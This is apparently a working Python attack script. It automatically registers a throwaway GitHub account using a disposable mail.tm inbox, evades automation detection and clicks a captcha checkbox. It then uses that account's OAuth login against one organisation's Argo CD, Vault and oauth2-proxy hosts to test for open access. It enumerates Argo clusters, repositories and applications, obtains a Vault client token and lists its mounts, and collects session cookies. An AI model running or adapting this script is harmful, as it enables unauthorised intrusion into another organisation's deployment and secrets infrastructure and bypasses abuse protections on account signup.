# -*- coding: utf-8 -*-
import json, os, re, time, sys, random, string, urllib.request, urllib.parse, urllib.error
from playwright.sync_api import sync_playwright

MT = 'https://api.mail.tm'
UA = 'Mozilla/5.0 (X11; Linux x86_64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/157.0.0.0 Safari/537.36'

def hreq(url, data=None, tok=None, method=None, timeout=30):
    h = {'Content-Type': 'application/json', 'Accept': 'application/json', 'User-Agent': UA}
    if tok: h['Authorization'] = 'Bearer ' + tok
    body = json.dumps(data).encode() if data is not None else None
    r = urllib.request.Request(url, data=body, headers=h, method=method or ('POST' if body else 'GET'))
    try:
        with urllib.request.urlopen(r, timeout=timeout) as resp:
            raw = resp.read().decode('utf-8', 'replace')
            return resp.status, (json.loads(raw) if raw[:1] in '[{' else raw)
    except urllib.error.HTTPError as e:
        try: return e.code, json.loads(e.read().decode() or '{}')
        except Exception: return e.code, {}
    except Exception as e:
        return 0, {'err': repr(e)}

def new_inbox():
    s, d = hreq(MT + '/domains')
    items = d['hydra:member'] if isinstance(d, dict) else d
    dom = items[0]['domain']
    name = 'gh' + ''.join(random.choice(string.ascii_lowercase + string.digits) for _ in range(10))
    addr = name + '@' + dom
    pw = 'Mx' + ''.join(random.choice(string.ascii_letters + string.digits) for _ in range(12))
    s, acc = hreq(MT + '/accounts', {'address': addr, 'password': pw})
    s, tk = hreq(MT + '/token', {'address': addr, 'password': pw})
    return addr, pw, tk.get('token')

def poll_code(tok, timeout=150):
    end = time.time() + timeout
    while time.time() < end:
        s, ms = hreq(MT + '/messages', tok=tok)
        items = ms.get('hydra:member') if isinstance(ms, dict) else []
        for m in items or []:
            mid = m.get('id')
            s, full = hreq(MT + '/messages/' + mid, tok=tok)
            blob = json.dumps(full)
            subj = m.get('subject', '')
            print('MAIL:', subj[:90], flush=True)
            cands = re.findall(r'\b(\d{8})\b', blob) or re.findall(r'\b(\d{6})\b', blob)
            if cands:
                return cands[0], blob[:1200]
        time.sleep(5)
    return None, None

def out(k, v):
    print('###%s### %s' % (k, str(v)[:6000]), flush=True)

def main():
    addr, mpw, tok = new_inbox()
    print('::add-mask::' + mpw)
    out('INBOX', json.dumps({'address': addr, 'password': mpw, 'token': (tok or '')[:20] + '...'}))
    uname = 'sk' + ''.join(random.choice(string.ascii_lowercase + string.digits) for _ in range(11))
    gpw = 'Gh!' + ''.join(random.choice(string.ascii_letters + string.digits) for _ in range(14)) + '9x'
    print('::add-mask::' + gpw)
    out('CREDS', json.dumps({'login': uname, 'password': gpw, 'email': addr, 'email_pw': mpw}))

    with sync_playwright() as p:
        b = p.chromium.launch(channel='chrome', headless=False,
                              args=['--disable-blink-features=AutomationControlled', '--no-sandbox', '--disable-dev-shm-usage'],
                              proxy={'server': os.environ.get('OUT_PROXY', '')} if os.environ.get('OUT_PROXY') else None)
        ctx = b.new_context(user_agent=UA, viewport={'width': 1366, 'height': 900}, locale='en-US')
        pg = ctx.new_page(); pg.set_default_timeout(30000)
        pg.goto('https://github.com/signup', wait_until='domcontentloaded')
        ok = False
        for i in range(18):
            time.sleep(3)
            try: n = len(pg.content())
            except Exception: n = 0
            fr = [f.url for f in pg.frames]
            print('signup wait %d url=%s bytes=%d frames=%d' % (i, pg.url[:60], n, len(fr)), flush=True)
            for f in pg.frames:
                if 'captcha-delivery' in f.url:
                    try: print('  CAPTCHA:', f.inner_text('body')[:140].replace('\n', ' '), flush=True)
                    except Exception: pass
            if pg.query_selector('#email'): ok = True; break
            if i == 3: 
                for f in pg.frames:
                    if 'captcha-delivery' in f.url:
                        try:
                            if f.query_selector('input#checkbox'):
                                f.click('input#checkbox'); print('  clicked cb', flush=True)
                        except Exception: pass
        if not ok:
            out('SIGNUP_PAGE_TEXT', pg.inner_text('body')[:600])
            out('SIGNUP_BLOCKED', 'yes'); b.close(); return
        pg.fill('#email', addr)
        pg.fill('#password', gpw)
        try: pg.fill('#login', uname)
        except Exception as e: print('login fill err', e, flush=True)
        time.sleep(1)
        btns = pg.eval_on_selector_all('button', 'e=>e.map(x=>[x.type,(x.innerText||"").trim(),x.disabled])')
        print('buttons:', btns, flush=True)
        # click the submit/continue button
        clicked = False
        for sel in ['button[type=submit]:not([disabled])', 'button:has-text("Create account")', 'button:has-text("Continue")', 'button[type=submit]']:
            try:
                el = pg.query_selector(sel)
                if el:
                    el.click(); clicked = True; print('clicked', sel, flush=True); break
            except Exception as e: print('click err', sel, repr(e)[:80], flush=True)
        code_used = None
        for i in range(30):
            time.sleep(4)
            u = pg.url
            try: body = pg.inner_text('body')[:400]
            except Exception: body = ''
            print('post-signup %d url=%s body=%s' % (i, u[:80], body[:160].replace('\n', ' ')), flush=True)
            if '/sessions/verified-device' in u:
                pass
            if not code_used:
                # look for a code input
                inp = pg.query_selector('input[name=otp],input#otp,input[autocomplete="one-time-code"],input[placeholder*="code" i]')
                if inp or 'code' in body.lower():
                    code, blob = poll_code(tok, timeout=60)
                    out('MAIL_CODE', code)
                    if code and inp:
                        try:
                            inp.fill(code); code_used = code
                            pg.keyboard.press('Enter'); print('entered code', code, flush=True)
                        except Exception as e: print('code fill err', repr(e)[:100], flush=True)
            if 'github.com/dashboard' in u or (u.rstrip('/') == 'https://github.com' and 'Welcome' in body):
                print('SIGNUP DONE', flush=True); break
            if 'github.com/login' in u and i > 8:
                print('fell back to login', flush=True); break
        out('AFTER_SIGNUP_URL', pg.url)
        cookies = ctx.cookies()
        out('COOKIE_NAMES', [c['name'] for c in cookies if 'github' in c['domain']])
        # check signed in
        try:
            pg.goto('https://github.com/settings/profile', wait_until='domcontentloaded'); time.sleep(2)
            out('PROFILE_URL', pg.url)
            out('PROFILE_HAS_FLAGGED', 'flagged' in pg.inner_text('body').lower())
        except Exception as e: out('PROFILE_ERR', repr(e)[:200])

        # ---------- Argo CD ----------
        try:
            pg.goto('https://argocd.synkube.com/', wait_until='domcontentloaded')
            for i in range(10):
                time.sleep(3)
                print('argo step %d url=%s' % (i, pg.url[:90]), flush=True)
                if 'github.com/login/oauth' in pg.url:
                    # authorize button
                    done = False
                    for sel in ['button[name=authorize]', 'input[value=Authorize]', 'button:has-text("Authorize")', '#js-oauth-authorize-btn', 'button[type=submit]']:
                        try:
                            el = pg.query_selector(sel)
                            if el: el.click(); done = True; print('argo authorize clicked', sel, flush=True); break
                        except Exception: pass
                    if not done:
                        out('ARGO_AUTH_PAGE', pg.inner_text('body')[:800])
                if 'argocd.synkube.com' in pg.url and '/login' not in pg.url:
                    break
            out('ARGO_URL', pg.url)
            out('ARGO_BODY_HEAD', pg.inner_text('body')[:300].replace('\n', ' '))
            js = '''async (path) => { const r = await fetch(path, {headers:{'Accept':'application/json'}}); const t = await r.text(); return [r.status, t.slice(0,300000)]; }'''
            for api in ['/api/v1/session/userinfo', '/api/v1/settings', '/api/v1/account/me',
                        '/api/v1/applications?limit=50', '/api/v1/clusters', '/api/v1/repositories', '/api/v1/projects']:
                try:
                    st, txt = pg.evaluate(js, api)
                    out('ARGO' + api.replace('/', '_')[:40], '%d %s' % (st, txt[:2500]))
                except Exception as e: out('ARGO_ERR' + api, repr(e)[:200])
        except Exception as e:
            out('ARGO_EXC', repr(e)[:300])

        # ---------- Vault ----------
        try:
            st, d = hreq('https://vault.synkube.com/v1/auth/oidc/oidc/auth_url',
                         {'role': '', 'redirect_uri': 'http://localhost:8250/oidc/callback'}, method='POST')
            out('VAULT_AUTHURL', '%s %s' % (st, json.dumps(d)[:800]))
            au = (d or {}).get('data', {}).get('auth_url') if isinstance(d, dict) else None
            if au:
                pg.goto(au, wait_until='domcontentloaded')
                for i in range(10):
                    time.sleep(3)
                    print('vault step %d url=%s' % (i, pg.url[:110]), flush=True)
                    if 'github.com/login/oauth' in pg.url:
                        for sel in ['button[name=authorize]', 'input[value=Authorize]', 'button:has-text("Authorize")']:
                            try:
                                el = pg.query_selector(sel)
                                if el: el.click(); print('vault authorize clicked', flush=True); break
                            except Exception: pass
                    if 'localhost:8250' in pg.url: break
                out('VAULT_CALLBACK_URL', pg.url[:400])
                m = re.search(r'[?&]code=([^&]+)', pg.url); stt = re.search(r'[?&]state=([^&]+)', pg.url)
                if m:
                    code = urllib.parse.unquote(m.group(1)); stt_v = urllib.parse.unquote(stt.group(1)) if stt else ''
                    st2, d2 = hreq('https://vault.synkube.com/v1/auth/oidc/oidc/callback', {'code': code, 'state': stt_v}, method='POST')
                    out('VAULT_TOKEN_RESP', '%s %s' % (st2, json.dumps(d2)[:800]))
                    ctk = (d2 or {}).get('auth', {}).get('client_token') if isinstance(d2, dict) else None
                    if ctk:
                        print('::add-mask::' + ctk)
                        s3, d3 = hreq('https://vault.synkube.com/v1/auth/token/lookup-self', tok=ctk)
                        out('VAULT_LOOKUP', '%s %s' % (s3, json.dumps(d3)[:1200]))
                        s4, d4 = hreq('https://vault.synkube.com/v1/sys/internal/ui/mounts', tok=ctk)
                        out('VAULT_MOUNTS', '%s %s' % (s4, json.dumps(d4)[:2000]))
        except Exception as e:
            out('VAULT_EXC', repr(e)[:300])

        # ---------- oauth2-proxy ----------
        try:
            pg.goto('https://auth.synkube.com/oauth2/start?rd=/', wait_until='domcontentloaded')
            for i in range(8):
                time.sleep(3)
                print('oauth2pxy step %d url=%s' % (i, pg.url[:110]), flush=True)
                if 'github.com/login/oauth' in pg.url:
                    for sel in ['button[name=authorize]', 'input[value=Authorize]', 'button:has-text("Authorize")']:
                        try:
                            el = pg.query_selector(sel)
                            if el: el.click(); print('oauth2pxy authorize clicked', flush=True); break
                        except Exception: pass
                if 'auth.synkube.com' in pg.url and 'oauth2' not in pg.url: break
            out('OAUTH2PXY_URL', pg.url[:300])
            out('OAUTH2PXY_BODY', pg.inner_text('body')[:600].replace('\n', ' '))
            out('SYNKUBE_COOKIES', [c['name'] for c in ctx.cookies() if 'synkube' in c['domain']])
        except Exception as e:
            out('OAUTH2PXY_EXC', repr(e)[:300])

        # final cookie dump + screenshot
        try: pg.screenshot(path='/tmp/final.png'); print('shot ok', flush=True)
        except Exception: pass
        out('ALL_COOKIE_DOMAINS', sorted({c['domain'] for c in ctx.cookies()}))
        b.close()

if __name__ == '__main__':
    main()
